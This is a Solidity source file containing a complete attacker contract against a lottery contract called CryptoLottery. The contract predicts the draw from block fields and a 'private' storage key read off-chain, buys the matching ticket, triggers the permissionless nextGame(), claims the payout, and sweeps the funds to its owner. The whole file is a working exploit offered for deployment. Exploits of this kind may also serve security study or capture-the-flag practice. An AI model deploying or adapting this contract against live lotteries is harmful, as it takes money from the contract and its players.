// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface ICryptoLottery {
    function _ticket_price() external view returns (uint256);
    function getTicketsCount() external view returns (uint256);
    function buyTicket(uint256[6] memory _numbers) external payable;
    function nextGame() external;
    function claimTicketReward(uint256 number) external;
    function getLastRound() external view returns (uint256 startTime, uint256 endTime, uint8 status, uint256[] memory win, uint256 number, uint256 tickets);
}

/// Exploits CryptoLottery's predictable draw (block.difficulty/prevrandao + block.timestamp +
/// block.coinbase + private _secret_key slot 30), permissionless nextGame(), and tier-7 payout
/// of 10x _ticket_price. Deploy, then call pwn(secretKey) with msg.value = price + topup.
/// Payout stays in this contract; owner calls sweep() to recover all native balance.
contract CryptoLotteryAttacker {
    ICryptoLottery public immutable lottery;
    address public immutable owner;

    constructor(address _lottery) {
        lottery = ICryptoLottery(_lottery);
        owner = msg.sender;
    }

    receive() external payable {}

    function sweep() external {
        require(msg.sender == owner, "only owner");
        (bool ok,) = payable(owner).call{value: address(this).balance}("");
        require(ok, "sweep failed");
    }

    function computeWin(uint256 key, uint256 max1, uint256 max2)
        internal
        view
        returns (uint256[6] memory)
    {
        while (true) {
            uint256[6] memory c;
            for (uint256 i = 0; i < 6; i++) {
                key += 1;
                uint256 r = uint256(keccak256(abi.encodePacked(key, block.difficulty, block.timestamp, block.coinbase)));
                c[i] = (i < 5 ? (r % max1) : (r % max2)) + 1;
            }
            uint256 num;
            for (uint256 i = 0; i < 6; i++) {
                for (uint256 j = 0; j < 6; j++) {
                    if (c[i] == c[j]) num += 1;
                }
            }
            if (num <= 6) return c;
        }
    }

    /// @param secretKey value of CryptoLottery storage slot 30 (_secret_key), readable off-chain
    function pwn(uint256 secretKey) external payable {
        uint256[6] memory win = computeWin(secretKey, 69, 26);
        uint256[6] memory ticket;
        uint256 picked;
        for (uint256 y = 0; y < 6 && picked < 3; y++) {
            if (win[y] != 6) {
                ticket[picked] = win[y];
                picked++;
            }
        }
        require(picked == 3, "need 3 non-6 winning numbers");
        uint256 price = lottery._ticket_price();
        uint256 payout = price * 10; // tier 7: _ticket_price * 10
        uint256 need = payout > address(lottery).balance + price ? payout - (address(lottery).balance + price) : 0;
        require(msg.value == price + need, "funding mismatch");
        uint256 ticketId = lottery.getTicketsCount();
        if (need > 0) {
            (bool ok,) = address(lottery).call{value: need}("");
            require(ok, "topup failed");
        }
        lottery.buyTicket{value: price}(ticket);
        lottery.nextGame();
        uint256 balBefore = address(this).balance;
        lottery.claimTicketReward(ticketId);
        require(address(this).balance >= balBefore + payout, "payout not received");
    }
}
